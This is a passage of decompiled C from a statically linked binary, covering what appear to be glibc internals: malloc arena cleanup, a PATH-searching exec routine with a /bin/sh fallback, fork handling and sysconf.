    FUN_00438ec0(puVar11,puVar4 + -0x10,*(ulong *)(puVar4 + -8) & 0xfffffffffffffff8,0);
  }
  lVar7 = *(long *)(in_FS_OFFSET + -0x30);
  *(undefined8 *)(in_FS_OFFSET + -0x30) = 0;
  if (lVar7 != 0) {
    LOCK();
    bVar13 = DAT_00562ed0 == 0;
    if (bVar13) {
      DAT_00562ed0 = 1;
    }
    UNLOCK();
    if (!bVar13) {
      FUN_00433a80(&DAT_00562ed0);
    }
    if (*(long *)(lVar7 + 0x828) == 0) {
      FUN_004200d0("a->attached_threads > 0","arena.c",0x389,"__malloc_arena_thread_freeres");
    }
    lVar8 = *(long *)(lVar7 + 0x828) + -1;
    *(long *)(lVar7 + 0x828) = lVar8;
    if (lVar8 == 0) {
      *(long *)(lVar7 + 0x820) = DAT_00562ec8;
      DAT_00562ec8 = lVar7;
    }
    iVar2 = DAT_00562ed0;
    LOCK();
    DAT_00562ed0 = 0;
    UNLOCK();
    if (1 < iVar2) {
      FUN_00433b40(&DAT_00562ed0);
      return;
    }
  }
  return;
}

// ---- FUN_004571c0 @ 004571c0 ----

undefined8 FUN_004571c0(char *param_1,long *param_2,undefined8 param_3)

{
  long lVar1;
  int iVar2;
  long lVar3;
  char *pcVar4;
  ulong uVar5;
  undefined1 *puVar6;
  long lVar7;
  ulong uVar8;
  long lVar9;
  char **ppcVar10;
  char **ppcVar11;
  undefined1 *puVar12;
  char **ppcVar13;
  undefined1 *puVar14;
  undefined1 *puVar15;
  char **ppcVar16;
  char **ppcVar17;
  char *pcVar18;
  long in_FS_OFFSET;
  char *local_98;
  char **local_90;
  undefined1 *local_88;
  char *local_80;
  ulong local_78;
  long local_70;
  ulong local_68;
  char **local_60;
  char *local_58;
  char *pcStack_50;
  long local_40;
  
  ppcVar11 = &local_98;
  ppcVar16 = &local_98;
  ppcVar13 = &local_98;
  ppcVar17 = &local_98;
  ppcVar10 = &local_98;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (*param_1 == '\0') {
    *(undefined4 *)(in_FS_OFFSET + -0x18) = 2;
  }
  else {
    lVar3 = thunk_FUN_0043ea70(param_1,0x2f);
    if (lVar3 == 0) {
      pcVar4 = (char *)FUN_00420c60("PATH");
      pcVar18 = "/bin:/usr/bin";
      if (pcVar4 != (char *)0x0) {
        pcVar18 = pcVar4;
      }
      lVar3 = thunk_FUN_0043ed60(param_1,0xff);
      local_70 = lVar3 + 1;
      if ((lVar3 != 0xff) || (param_1[0xff] == '\0')) {
        local_68 = lVar3;
        lVar3 = thunk_FUN_0043ed60(pcVar18,0xfff);
        local_60 = (char **)(lVar3 + 1);
        local_68 = local_68 + 3 + lVar3;
        iVar2 = FUN_0049ecf0(local_68);
        uVar8 = local_68;
        if (iVar2 != 0) {
          ppcVar17 = &local_98;
          while (ppcVar11 != (char **)((long)&local_98 - (local_68 + 0xf & 0xfffffffffffff000))) {
            ppcVar16 = (char **)((long)ppcVar17 + -0x1000);
            *(undefined8 *)((long)ppcVar17 + -8) = *(undefined8 *)((long)ppcVar17 + -8);
            ppcVar11 = (char **)((long)ppcVar17 + -0x1000);
            ppcVar17 = (char **)((long)ppcVar17 + -0x1000);
          }
          uVar5 = (ulong)((uint)(local_68 + 0xf) & 0xff0);
          lVar3 = -uVar5;
          puVar12 = (undefined1 *)((long)ppcVar16 + lVar3);
          if (uVar5 != 0) {
            *(undefined8 *)((long)ppcVar16 + -8) = *(undefined8 *)((long)ppcVar16 + -8);
          }
          local_68 = local_68 & 0xffffffffffffff00;
          local_78 = uVar8;
          local_80 = param_1;
LAB_0045731a:
          do {
            *(undefined8 *)(puVar12 + -8) = 0x457327;
            pcVar4 = (char *)thunk_FUN_0043eae0(pcVar18,0x3a);
            if (pcVar4 + -(long)pcVar18 < local_60) {
              *(undefined8 *)(puVar12 + -8) = 0x4573af;
              puVar6 = (undefined1 *)
                       FUN_0045c2e0((long)ppcVar16 + lVar3,pcVar18,pcVar4 + -(long)pcVar18,local_78)
              ;
              *puVar6 = 0x2f;
              *(undefined8 *)(puVar12 + -8) = 0x4573c9;
              thunk_FUN_0043e600(puVar6 + (pcVar18 < pcVar4),local_80,local_70);
              *(undefined8 *)(puVar12 + -8) = 0x4573d7;
              FUN_00457190((long)ppcVar16 + lVar3,param_2,param_3);
              iVar2 = *(int *)(in_FS_OFFSET + -0x18);
              if (iVar2 == 8) {
                lVar9 = 0;
                local_88 = puVar12;
                if (*param_2 != 0) {
LAB_0045758c:
                  lVar7 = lVar9 + 1;
                  if (param_2[lVar7] != 0) goto LAB_00457580;
                  uVar8 = lVar9 * 8 + 0x27;
                  for (puVar6 = puVar12; puVar6 != puVar12 + -(uVar8 & 0xfffffffffffff000);
                      puVar6 = puVar6 + -0x1000) {
                    *(undefined8 *)(puVar6 + -8) = *(undefined8 *)(puVar6 + -8);
                  }
                  uVar8 = (ulong)((uint)uVar8 & 0xff0);
                  lVar1 = -uVar8;
                  puVar15 = puVar6 + lVar1;
                  if (uVar8 != 0) {
                    *(undefined8 *)(puVar6 + -8) = *(undefined8 *)(puVar6 + -8);
                  }
                  ppcVar17 = (char **)((ulong)(puVar6 + lVar1 + 7) & 0xfffffffffffffff8);
                  uVar8 = (ulong)(puVar6 + lVar1 + 7) >> 3;
                  *(char **)(uVar8 * 8) = "/bin/sh";
                  *(long *)(uVar8 * 8 + 8) = (long)ppcVar16 + lVar3;
                  puVar12 = puVar6 + lVar1;
                  if (lVar7 == 1) goto LAB_00457611;
                  local_98 = "/bin/sh";
                  *(undefined8 *)(puVar6 + lVar1 + -8) = 0x45768c;
                  local_90 = ppcVar17;
                  FUN_0045c2a0(ppcVar17 + 2,param_2 + 1,lVar7 * 8,lVar9 * 8 + 8);
                  ppcVar17 = local_90;
                  pcVar18 = local_98;
                  goto LAB_00457619;
                }
                ppcVar17 = &local_58;
                local_58 = "/bin/sh";
                pcStack_50 = (char *)((long)ppcVar16 + lVar3);
LAB_00457611:
                puVar15 = puVar12;
                ppcVar17[2] = (char *)0x0;
                pcVar18 = "/bin/sh";
LAB_00457619:
                *(undefined8 *)(puVar15 + -8) = 0x457627;
                FUN_00457190(pcVar18,ppcVar17,param_3);
                iVar2 = *(int *)(in_FS_OFFSET + -0x18);
                puVar12 = local_88;
              }
              goto LAB_004573ec;
            }
            pcVar18 = pcVar4;
          } while (*pcVar4 != '\0');
LAB_0045733f:
          ppcVar10 = (char **)puVar12;
          if ((char)local_68 != '\0') {
            *(undefined4 *)(in_FS_OFFSET + -0x18) = 0xd;
          }
          goto LAB_00457224;
        }
      }
      *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x24;
      ppcVar10 = &local_98;
    }
    else {
      FUN_00457190(param_1,param_2,param_3);
      ppcVar10 = &local_98;
      if (*(int *)(in_FS_OFFSET + -0x18) == 8) {
        lVar3 = 0;
        if (*param_2 != 0) {
LAB_0045748d:
          lVar9 = lVar3 + 1;
          if (param_2[lVar9] != 0) goto LAB_00457480;
          uVar8 = lVar3 * 8 + 0x27;
          ppcVar16 = &local_98;
          while (ppcVar13 != (char **)((long)&local_98 - (uVar8 & 0xfffffffffffff000))) {
            ppcVar17 = (char **)((long)ppcVar16 + -0x1000);
            *(undefined8 *)((long)ppcVar16 + -8) = *(undefined8 *)((long)ppcVar16 + -8);
            ppcVar13 = (char **)((long)ppcVar16 + -0x1000);
            ppcVar16 = (char **)((long)ppcVar16 + -0x1000);
          }
          uVar8 = (ulong)((uint)uVar8 & 0xff0);
          lVar7 = -uVar8;
          ppcVar16 = (char **)((long)ppcVar17 + lVar7);
          puVar14 = (undefined1 *)((long)ppcVar17 + lVar7);
          if (uVar8 != 0) {
            *(undefined8 *)((long)ppcVar17 + -8) = *(undefined8 *)((long)ppcVar17 + -8);
          }
          *(char **)((long)ppcVar17 + lVar7) = "/bin/sh";
          *(char **)((long)ppcVar17 + lVar7 + 8) = param_1;
          ppcVar10 = (char **)((long)ppcVar17 + lVar7);
          if (lVar9 == 1) goto LAB_00457502;
          *(undefined8 *)((long)ppcVar17 + lVar7 + -8) = 0x457557;
          local_60 = (char **)((long)ppcVar17 + lVar7);
          FUN_0045c2a0((undefined1 *)((long)ppcVar17 + lVar7 + 0x10),param_2 + 1,lVar9 * 8,
                       lVar3 * 8 + 8);
          ppcVar16 = local_60;
          goto LAB_0045750a;
        }
        local_58 = "/bin/sh";
        ppcVar16 = &local_58;
        ppcVar10 = &local_98;
        pcStack_50 = param_1;
LAB_00457502:
        puVar14 = (undefined1 *)ppcVar10;
        ppcVar16[2] = (char *)0x0;
LAB_0045750a:
        *(undefined8 *)(puVar14 + -8) = 0x457518;
        FUN_00457190("/bin/sh",ppcVar16,param_3);
        ppcVar10 = &local_98;
      }
    }
  }
  goto LAB_00457224;
LAB_00457580:
  lVar9 = lVar7;
  if (lVar7 == 0x7ffffffe) goto LAB_004576ac;
  goto LAB_0045758c;
LAB_004576ac:
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 7;
  iVar2 = *(int *)(in_FS_OFFSET + -0x18);
LAB_004573ec:
  if (iVar2 == 0xd) {
    local_68 = CONCAT71(local_68._1_7_,1);
  }
  else {
    ppcVar10 = (char **)puVar12;
    if (iVar2 < 0xe) {
      if (iVar2 != 2) goto LAB_00457224;
    }
    else if (iVar2 != 0x6e) {
      if (iVar2 < 0x6f) {
        if (1 < iVar2 - 0x13U) goto LAB_00457224;
      }
      else if (iVar2 != 0x74) goto LAB_00457224;
    }
  }
  if (*pcVar4 == '\0') goto LAB_0045733f;
  pcVar18 = pcVar4 + 1;
  goto LAB_0045731a;
LAB_00457480:
  lVar3 = lVar9;
  if (lVar9 == 0x7ffffffe) goto LAB_00457648;
  goto LAB_0045748d;
LAB_00457648:
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 7;
  ppcVar10 = &local_98;
LAB_00457224:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0xffffffff;
  }
  *(code **)((long)ppcVar10 + -8) = FUN_004576e0;
  FUN_0045c240();
}

// ---- FUN_00457970 @ 00457970 ----
int FUN_00457970(void)

{
  undefined8 *puVar1;
  char cVar2;
  int iVar3;
  undefined8 uVar4;
  long lVar5;
  long lVar6;
  uint *puVar7;
  undefined8 *puVar8;
  ulong uVar9;
  long *plVar10;
  long *plVar11;
  undefined8 *puVar12;
  undefined4 uVar13;
  undefined8 *puVar14;
  long in_FS_OFFSET;
  bool bVar15;
  bool bVar16;
  byte bVar17;
  undefined1 local_108 [200];
  long local_40;
  
  cVar2 = DAT_005503e0;
  bVar17 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  bVar15 = DAT_005503e0 == '\0';
  uVar4 = FUN_00458340(bVar15);
  if (cVar2 == '\0') {
    if (PTR_FUN_0054ef70 != (undefined *)0x0) {
      FUN_004b15a0(local_108);
    }
    FUN_0049ac90();
    FUN_00432f80();
    if (PTR_FUN_0054ef28 == (undefined *)0x0) {
      iVar3 = FUN_004a7e40();
    }
    else {
      FUN_0043bda0();
      iVar3 = FUN_004a7e40();
    }
    if (iVar3 != 0) {
      uVar13 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      if (PTR_FUN_0054efc0 != (undefined *)0x0) {
        FUN_0043be30();
      }
      FUN_00433010();
      FUN_0049ad20();
      goto LAB_00457cfc;
    }
    DAT_0054fac0 = 1;
    DAT_00563a40 = 0;
    DAT_00562e40 = 0;
    _DAT_00562e20 = _DAT_00562e20 + 4;
    if (PTR_0054ef20 != (undefined *)0x0) {
      func_0x00000000();
    }
    if (PTR_0054ef90 != (undefined *)0x0) {
      func_0x00000000();
    }
    if (PTR_FUN_0054eef8 != (undefined *)0x0) {
      FUN_00483620();
    }
    if (PTR_FUN_0054efa0 != (undefined *)0x0) {
      FUN_00420510();
    }
    if (PTR_FUN_0054ef58 != (undefined *)0x0) {
      FUN_0043bed0();
    }
    for (lVar5 = FUN_00432f40(); lVar6 = FUN_00432f50(), lVar5 != lVar6; lVar5 = FUN_00432f60(lVar5)
        ) {
      puVar7 = (uint *)FUN_00432f70(lVar5);
      if ((*puVar7 & 0x8000) == 0) {
        lVar6 = FUN_00432f70(lVar5);
        puVar1 = *(undefined8 **)(lVar6 + 0x88);
        *puVar1 = 0;
        puVar1[1] = 0;
      }
    }
    FUN_00433080();
    FUN_0049ad90();
    if (PTR_FUN_0054eed0 != (undefined *)0x0) {
      FUN_004b16c0(local_108);
    }
  }
  else {
    iVar3 = FUN_004a7e40();
    if (iVar3 != 0) {
      uVar13 = *(undefined4 *)(in_FS_OFFSET + -0x18);
LAB_00457cfc:
      FUN_004584a0(2,bVar15,uVar4);
      if (iVar3 < 0) {
        *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar13;
      }
      goto LAB_00457d1c;
    }
    _DAT_00562e20 = _DAT_00562e20 + 4;
  }
  _DAT_005504a0 = 0;
  DAT_00550490_4 = SUB1612((undefined1  [16])0x0,4);
  _DAT_00550490 = 1;
  _DAT_00550420 = 0;
  DAT_00550410_4 = SUB1612((undefined1  [16])0x0,4);
  _DAT_00550410 = 1;
  _DAT_00550480 = (undefined1  [16])0x0;
  _DAT_00550400 = (undefined1  [16])0x0;
  puVar1 = *(undefined8 **)(in_FS_OFFSET + 0x10);
  if (DAT_00563a48 != 0) {
    plVar11 = (long *)(DAT_00563a48 & 0xfffffffffffffffe);
    if ((DAT_00563a48 & 1) == 0) {
      lVar5 = *plVar11;
      plVar11 = (long *)plVar11[1];
      *(long **)(lVar5 + 8) = plVar11;
      *plVar11 = lVar5;
    }
    else {
      puVar8 = &DAT_00563a80;
      plVar10 = (long *)DAT_00563a80[1];
      puVar14 = DAT_00563a80;
      if ((undefined8 **)plVar10 == &DAT_00563a80) {
        puVar8 = &DAT_00563a60;
        plVar10 = (long *)DAT_00563a60[1];
        puVar14 = DAT_00563a60;
        if ((undefined8 **)plVar10 == &DAT_00563a60) goto LAB_00457ea1;
      }
      if (plVar11 != plVar10) {
        FUN_004200d0("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks");
      }
      *plVar11 = (long)puVar14;
      plVar11[1] = (long)puVar8;
      *puVar8 = plVar11;
    }
LAB_00457ea1:
    DAT_00563a48 = 0;
  }
  puVar14 = DAT_00563a80;
  if ((undefined8 **)DAT_00563a80 == &DAT_00563a80) {
    if ((undefined8 **)DAT_00563a70 != &DAT_00563a70) goto LAB_00457ad6;
  }
  else {
    do {
      if (puVar1 != puVar14 + -0x58) {
        *(undefined4 *)(puVar14 + 2) = 0;
        DAT_00563a50 = DAT_00563a50 + puVar14[0x7b];
        if (*(char *)(puVar14 + 0x6a) != '\0') {
          puVar14[10] = 0;
          puVar8 = puVar14 + 0x4b;
          puVar14[0x49] = 0;
          puVar12 = (undefined8 *)((ulong)(puVar14 + 0xb) & 0xfffffffffffffff8);
          for (uVar9 = (ulong)(((int)puVar14 -
                               (int)(undefined8 *)((ulong)(puVar14 + 0xb) & 0xfffffffffffffff8)) +
                               0x250U >> 3); uVar9 != 0; uVar9 = uVar9 - 1) {
            *puVar12 = 0;
            puVar12 = puVar12 + (ulong)bVar17 * -2 + 1;
          }
          *(undefined1 *)(puVar14 + 0x6a) = 0;
          do {
            puVar12 = (undefined8 *)*puVar8;
            if (puVar12 != (undefined8 *)0x0) {
              *puVar12 = 0;
              puVar12[0x3f] = 0;
              uVar9 = (ulong)(((int)puVar12 -
                              (int)(undefined8 *)((ulong)(puVar12 + 1) & 0xfffffffffffffff8)) +
                              0x200U >> 3);
              puVar12 = (undefined8 *)((ulong)(puVar12 + 1) & 0xfffffffffffffff8);
              for (; uVar9 != 0; uVar9 = uVar9 - 1) {
                *puVar12 = 0;
                puVar12 = puVar12 + (ulong)bVar17 * -2 + 1;
              }
              *(undefined1 *)(puVar14 + 0x6a) = 1;
            }
            puVar8 = puVar8 + 1;
          } while (puVar14 + 0x6a != puVar8);
        }
        if (PTR_FUN_0054ef18 != (undefined *)0x0) {
          FUN_00483510(puVar14 + -0x58);
        }
      }
      puVar14 = (undefined8 *)*puVar14;
    } while ((undefined8 **)puVar14 != &DAT_00563a80);
    if ((undefined8 **)DAT_00563a70 != &DAT_00563a70) {
LAB_00457ad6:
      bVar16 = PTR_FUN_0054ef18 != (undefined *)0x0;
      puVar14 = DAT_00563a70;
      do {
        while ((puVar1 != puVar14 + -0x58 && (bVar16))) {
          FUN_00483510();
          puVar14 = (undefined8 *)*puVar14;
          if ((undefined8 **)puVar14 == &DAT_00563a70) goto LAB_00457b16;
        }
        puVar14 = (undefined8 *)*puVar14;
      } while ((undefined8 **)puVar14 != &DAT_00563a70);
    }
LAB_00457b16:
    if ((undefined8 **)DAT_00563a80 != &DAT_00563a80) {
      DAT_00563a80[1] = &DAT_00563a60;
      *DAT_00563a88 = DAT_00563a60;
      DAT_00563a60[1] = DAT_00563a88;
      DAT_00563a60 = DAT_00563a80;
    }
  }
  lVar5 = puVar1[0x58];
  plVar11 = (long *)puVar1[0x59];
  *(long **)(lVar5 + 8) = plVar11;
  *plVar11 = lVar5;
  DAT_00563a80 = &DAT_00563a80;
  DAT_00563a88 = &DAT_00563a80;
  DAT_00563a70 = &DAT_00563a70;
  _DAT_00563a78 = &DAT_00563a70;
  if (*(int *)(in_FS_OFFSET + 0x614) == 2) {
    DAT_00563a70 = puVar1 + 0x58;
    puVar1[0x58] = &DAT_00563a70;
    puVar1[0x59] = &DAT_00563a70;
    _DAT_00563a78 = DAT_00563a70;
  }
  else {
    DAT_00563a80 = puVar1 + 0x58;
    puVar1[0x58] = &DAT_00563a80;
    puVar1[0x59] = &DAT_00563a80;
    DAT_00563a88 = DAT_00563a80;
  }
  iVar3 = 0;
  FUN_004584a0(1,bVar15,uVar4);
LAB_00457d1c:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar3;
  }
  FUN_0045c240();
}

// ---- FUN_00457fc0 @ 00457fc0 ----
undefined8 FUN_00457fc0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  long lVar2;
  char cVar3;
  long lVar4;
  undefined8 *puVar5;
  bool bVar6;
  
  LOCK();
  bVar6 = DAT_00562f00 == 0;
  if (bVar6) {
    DAT_00562f00 = 1;
  }
  UNLOCK();
  if (!bVar6) {
    FUN_00433a80(&DAT_00562f00);
  }
  if (DAT_00562f08 == 0) {
    DAT_00562f30 = &DAT_00562f38;
    DAT_00562f28 = _UNK_00519478;
    DAT_00562f20 = 0;
LAB_00458017:
    puVar5 = (undefined8 *)(DAT_00562f30 + DAT_00562f20 * 0x28);
  }
  else {
    if (DAT_00562f28 == -1) goto LAB_00458130;
    if (DAT_00562f28 != DAT_00562f20) goto LAB_00458017;
    cVar3 = FUN_004a02a0(&DAT_00562f20,&DAT_00562f38,0x28);
    if (cVar3 == '\0') {
      if (DAT_00562f30 != &DAT_00562f38) {
        FUN_0043c9f0();
      }
      DAT_00562f30 = &DAT_00562f38;
      DAT_00562f20 = _DAT_00519480;
      DAT_00562f28 = _UNK_00519488;
      goto LAB_00458130;
    }
    puVar5 = (undefined8 *)(DAT_00562f30 + DAT_00562f20 * 0x28);
  }
  lVar2 = DAT_00562f08;
  DAT_00562f20 = DAT_00562f20 + 1;
  if (puVar5 != (undefined8 *)0x0) {
    *puVar5 = param_1;
    puVar5[1] = param_2;
    puVar5[2] = param_3;
    puVar5[3] = param_4;
    lVar4 = lVar2 + 1;
    if (lVar2 == -1) {
      FUN_0042cbc0("fork handler counter overflow");
    }
    DAT_00562f08 = lVar4;
    puVar5[4] = lVar4;
    iVar1 = DAT_00562f00;
    LOCK();
    DAT_00562f00 = 0;
    UNLOCK();
    if (1 < iVar1) {
      FUN_00433b40(&DAT_00562f00);
    }
    return 0;
  }
LAB_00458130:
  iVar1 = DAT_00562f00;
  LOCK();
  DAT_00562f00 = 0;
  UNLOCK();
  if (1 < iVar1) {
    FUN_00433b40(&DAT_00562f00);
  }
  return 0xc;
}

// ---- FUN_00459670 @ 00459670 ----

char * FUN_00459670(int param_1)

{
  int iVar1;
  long lVar2;
  char *pcVar3;
  char *pcVar4;
  ulong uVar5;
  long in_FS_OFFSET;
  char *local_68 [2];
  char local_58 [40];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 - 0xb9U < 0xf) {
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      pcVar3 = (char *)FUN_004a79d0(param_1);
      return pcVar3;
    }
    goto LAB_00459c15;
  }
  pcVar3 = DAT_00563af0;
  if (0x8b < param_1) {
    if (param_1 == 0xf9) {
      if (DAT_00563af0 == (char *)0x0) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_004200d0("GLRO(dl_minsigstacksize) != 0","../sysdeps/unix/sysv/linux/x86/../sysconf.c"
                       ,0x57,"linux_sysconf");
        }
        goto LAB_00459c15;
      }
    }
    else if (param_1 == 0xfa) {
      if (DAT_00563af0 == (char *)0x0) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_004200d0("minsigstacksize != 0","../sysdeps/unix/sysv/linux/sysconf-sigstksz.h",0x19,
                       "sysconf_sigstksz");
        }
        goto LAB_00459c15;
      }
      pcVar3 = (char *)((long)DAT_00563af0 * 4);
      if ((long)DAT_00563af0 < 0x800) {
        pcVar3 = (char *)0x2000;
      }
    }
    else {
      if (param_1 != 0x95) {
        if (0xaf < param_1) {
          switch(param_1) {
          case 0xb0:
          case 0xed:
switchD_00459928_caseD_7d:
            if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
              pcVar3 = "ILP32_OFF32";
LAB_00459a35:
              pcVar3 = (char *)FUN_00459520(pcVar3);
              return pcVar3;
            }
            goto LAB_00459c15;
          case 0xb1:
          case 0xee:
switchD_00459928_caseD_7e:
            if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) goto LAB_00459c15;
            pcVar3 = "ILP32_OFFBIG";
            goto LAB_00459a35;
          case 0xb2:
          case 0xef:
            goto switchD_00459928_caseD_5b;
          case 0xb3:
          case 0xb5:
          case 0xb6:
          case 0xb7:
          case 0xb8:
          case 0xf0:
          case 0xf2:
          case 0xf3:
          case 0xf4:
          case 0xf5:
          case 0xf6:
            goto switchD_00459928_caseD_4c;
          case 0xb4:
switchD_00459928_caseD_6a:
            pcVar3 = (char *)0x40;
            goto LAB_00459880;
          default:
            goto switchD_0045986b_caseD_29;
          case 0xeb:
          case 0xec:
            goto switchD_00459928_caseD_4d;
          }
        }
LAB_00459950:
        uVar5 = 1L << ((char)param_1 + 0x81U & 0x3f);
        if ((uVar5 & 0x1ffdea3fffb82) != 0) goto switchD_00459928_caseD_4c;
        if ((uVar5 & 0x210c000460) == 0) {
          if ((uVar5 & 0x5000001d) == 0) goto switchD_0045986b_caseD_29;
          goto switchD_00459928_caseD_5b;
        }
      }
switchD_00459928_caseD_4d:
      pcVar3 = (char *)0x31069;
    }
    goto LAB_00459880;
  }
  if (0x89 < param_1) goto switchD_00459928_caseD_4d;
  if (param_1 == 3) {
    iVar1 = FUN_0045a3e0("/proc/sys/kernel/ngroups_max",0x80000);
    if (iVar1 == -1) {
switchD_0045986b_caseD_3:
      pcVar3 = (char *)0x10000;
    }
    else {
LAB_004597f9:
      do {
        lVar2 = FUN_0045a510(iVar1,local_58,0x1f);
        if (lVar2 != -1) {
          FUN_0045a210(iVar1);
          if (lVar2 < 1) goto LAB_00459854;
          local_58[lVar2] = '\0';
          pcVar3 = (char *)FUN_00420da0(local_58,local_68,10);
          if ((local_68[0] == local_58) || ((*local_68[0] != '\0' && (*local_68[0] != '\n'))))
          goto LAB_00459854;
          goto LAB_00459880;
        }
      } while (*(int *)(in_FS_OFFSET + -0x18) == 4);
      FUN_0045a210(iVar1);
LAB_00459854:
      switch(param_1) {
      case 1:
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          pcVar3 = (char *)FUN_004a7f20();
          return pcVar3;
        }
        goto LAB_00459c15;
      case 2:
        iVar1 = FUN_0045a680();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 3:
        goto switchD_0045986b_caseD_3;
      case 4:
        iVar1 = FUN_0045a6a0();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 5:
switchD_00459928_caseD_6c:
        pcVar3 = &DAT_00000010;
        break;
      case 7:
      case 8:
switchD_00459928_caseD_5b:
        pcVar3 = (char *)0x1;
        break;
      case 9:
      case 10:
      case 0xb:
      case 0xc:
      case 0xd:
      case 0xe:
      case 0xf:
      case 0x10:
      case 0x11:
      case 0x12:
      case 0x13:
      case 0x14:
      case 0x15:
      case 0x16:
      case 0x1d:
        goto switchD_00459928_caseD_4d;
      case 0x19:
switchD_00459928_caseD_6d:
        pcVar3 = (char *)0x14;
        break;
      case 0x1a:
      case 0x21:
switchD_00459928_caseD_57:
        pcVar3 = (char *)0x7fffffff;
        break;
      case 0x1c:
        pcVar3 = (char *)0x8000;
        break;
      case 0x1e:
        iVar1 = FUN_0045a6f0();
        pcVar3 = (char *)(long)iVar1;
        break;
      case 0x1f:
      case 0x2a:
switchD_00459928_caseD_48:
        pcVar3 = (char *)0x20;
        break;
      case 0x24:
      case 0x26:
        pcVar3 = (char *)0x63;
        break;
      case 0x25:
      case 0x2b:
      case 0x2d:
switchD_00459928_caseD_78:
        pcVar3 = (char *)0x800;
        break;
      case 0x27:
        pcVar3 = (char *)0x3e8;
        break;
      case 0x28:
switchD_00459928_caseD_73:
        pcVar3 = (char *)0xff;
        break;
      default:
switchD_0045986b_caseD_29:
        *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x16;
      case 0:
      case 6:
      case 0x17:
      case 0x18:
      case 0x1b:
      case 0x20:
      case 0x22:
      case 0x23:
switchD_00459928_caseD_4c:
        pcVar3 = (char *)0xffffffffffffffff;
        break;
      case 0x2c:
switchD_00459928_caseD_6e:
        pcVar3 = (char *)0x7fff;
      }
    }
    goto LAB_00459880;
  }
  if (param_1 == 0x22) {
    iVar1 = FUN_0045a5a0(0xb,local_68);
    pcVar3 = local_68[0];
    if (iVar1 != 0) {
      iVar1 = FUN_0045a3e0("/proc/sys/kernel/rtsig-max",0x80000);
      if (iVar1 == -1) goto switchD_00459928_caseD_4c;
      goto LAB_004597f9;
    }
    goto LAB_00459880;
  }
  if (param_1 == 0) {
    iVar1 = FUN_0045a5a0(3,local_68);
    pcVar3 = (char *)0x20000;
    if (iVar1 == 0) {
      if ((char *)0x7ffff < local_68[0]) {
        pcVar3 = (char *)((ulong)local_68[0] >> 2);
      }
      pcVar4 = (char *)0x600000;
      if (pcVar3 < (char *)0x600001) {
        pcVar4 = pcVar3;
      }
      if ((char *)0x7ffff < local_68[0]) {
        pcVar3 = pcVar4;
      }
    }
    goto LAB_00459880;
  }
  if (0x7e < param_1) goto LAB_00459950;
  if (param_1 < 0x47) {
    if (param_1 < 0x2e) {
      if (-1 < param_1) goto LAB_00459854;
    }
    else {
      uVar5 = 1L << ((char)param_1 - 0x2eU & 0x3f);
      if ((uVar5 & 0x1fbf98) != 0) goto switchD_00459928_caseD_4c;
      if ((uVar5 & 0x600067) != 0) goto switchD_00459928_caseD_4d;
      pcVar3 = (char *)0x400;
      if ((uVar5 & 0x1804000) != 0) goto LAB_00459880;
    }
    goto switchD_0045986b_caseD_29;
  }
  switch(param_1) {
  case 0x48:
  case 0x6b:
    goto switchD_00459928_caseD_48;
  case 0x49:
  case 0x5a:
    pcVar3 = (char *)0x4;
    break;
  case 0x4a:
    pcVar3 = (char *)0x400;
    break;
  case 0x4b:
    if (DAT_00563af0 == (char *)0x0) {
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        FUN_004200d0("pthread_stack_min != 0",
                     "../sysdeps/unix/sysv/linux/sysconf-pthread_stack_min.h",0x1a,
                     "__get_pthread_stack_min");
      }
      goto LAB_00459c15;
    }
    if ((long)DAT_00563af0 < 0x4000) {
      pcVar3 = (char *)0x4000;
    }
    break;
  case 0x4c:
  case 0x5c:
  case 0x61:
  case 0x75:
    goto switchD_00459928_caseD_4c;
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x5f:
  case 0x60:
    goto switchD_00459928_caseD_4d;
  case 0x53:
    iVar1 = FUN_0045ac10();
    pcVar3 = (char *)(long)iVar1;
    break;
  case 0x54:
    iVar1 = FUN_0045abd0();
    pcVar3 = (char *)(long)iVar1;
    break;
  case 0x55:
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      pcVar3 = (char *)FUN_0045ac50();
      return pcVar3;
    }
    goto LAB_00459c15;
  case 0x56:
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      pcVar3 = (char *)FUN_0045acf0();
      return pcVar3;
    }
    goto LAB_00459c15;
  case 0x57:
  case 0x68:
  case 0x79:
  case 0x7a:
  case 0x7b:
  case 0x7c:
    goto switchD_00459928_caseD_57;
  case 0x58:
    pcVar3 = (char *)0x2000;
    break;
  case 0x59:
    pcVar3 = (char *)0x2bc;
    break;
  case 0x5b:
  case 0x5d:
  case 0x5e:
  case 0x62:
  case 99:
  case 100:
    goto switchD_00459928_caseD_5b;
  case 0x65:
    pcVar3 = (char *)0x8;
    break;
  case 0x66:
  case 0x6f:
    pcVar3 = (char *)0x7f;
    break;
  case 0x67:
  case 0x70:
    pcVar3 = (char *)0xffffffffffffff80;
    break;
  case 0x69:
    pcVar3 = (char *)0xffffffff80000000;
    break;
  case 0x6a:
    goto switchD_00459928_caseD_6a;
  case 0x6c:
    goto switchD_00459928_caseD_6c;
  case 0x6d:
    goto switchD_00459928_caseD_6d;
  case 0x6e:
  case 0x71:
    goto switchD_00459928_caseD_6e;
  case 0x72:
